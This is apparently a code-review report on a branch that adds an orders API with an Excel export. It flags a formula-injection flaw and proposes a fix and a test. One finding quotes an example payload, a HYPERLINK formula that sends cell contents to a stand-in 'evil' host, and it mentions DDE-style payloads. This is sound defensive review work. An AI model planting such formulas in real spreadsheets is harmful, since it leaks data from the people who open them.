VERDICT: CHANGES

## Summary
- The branch adds a read-only `/api/orders` API (list, detail, Excel export) and moves the production delivery block and status labels into `app/production/service.py`.
- Access control matches the spec: `records.view` for everything, and `orders.capture` alone only for the list with a non-blank exact `plate_number`/`order_number`. CSRF exemption is the standard `/api` pattern, and every response is `no-store`.
- All the new SQL uses bound parameters through `psycopg.sql`. No user text reaches the query text.
- One blocking issue: the Excel export writes free text such as `requested_by`, `order_number` and the cities into cells as-is, so any value that starts with `=` becomes a live spreadsheet formula (formula injection).

## Findings
1. app/orders/service.py `_workbook` (the `sheet.append([...])` row): openpyxl stores any string that starts with `=` as a formula. I checked this in the worktree's venv: `sheet.append(['=1+1'])` gives `data_type == 'f'`. `requested_by`, `order_number` and the city names are free text. They come from the point-of-sale form and from parsed customer pedido files (`xlsx_extract.py`, `pdf_extract.py`). So a value like `=HYPERLINK("http://evil/?"&A1,"x")` or a DDE-style payload runs as a formula when staff open `pedidos_*.xlsx` in Excel. It can leak cell contents or start external requests. The fix: write every text cell as a literal string. After each `append`, set `cell.data_type = "s"` on the text columns (Orden, Cliente, Ciudad, Forma de pago, the label columns). Or neutralize values that start with `=`, `+`, `-`, `@`, tab or CR (for example, prefix them with `'`). Then add a test in `tests/api/test_orders_api.py` that seeds `requested_by="=1+1"` and asserts the exported cell has `data_type == "s"` and the value `=1+1`.

## Notes
- With `orders.capture` alone, a user who knows an exact plate or order number sees that order's `requested_by`, its totals and its payment method in the list. That is the access the spec intends for the /ingest duplicate warnings. Extra filters such as `q` or `customer` can only narrow the result. The detail and the export stay closed to this role, and the tests cover it.
- A user can type `%`/`_` wildcards into `customer` and `q` inside the ILIKE. This only widens matches for users who can already read every order, so it isn't a problem.
- The detail returns the customer's personal data (document number, phone, email, address) to `records.view` holders. The /records Jinja detail already shows these to the same users, so nothing new is exposed. Nothing new is logged.
- No new dependencies (openpyxl was already present), no secrets, and no schema change.
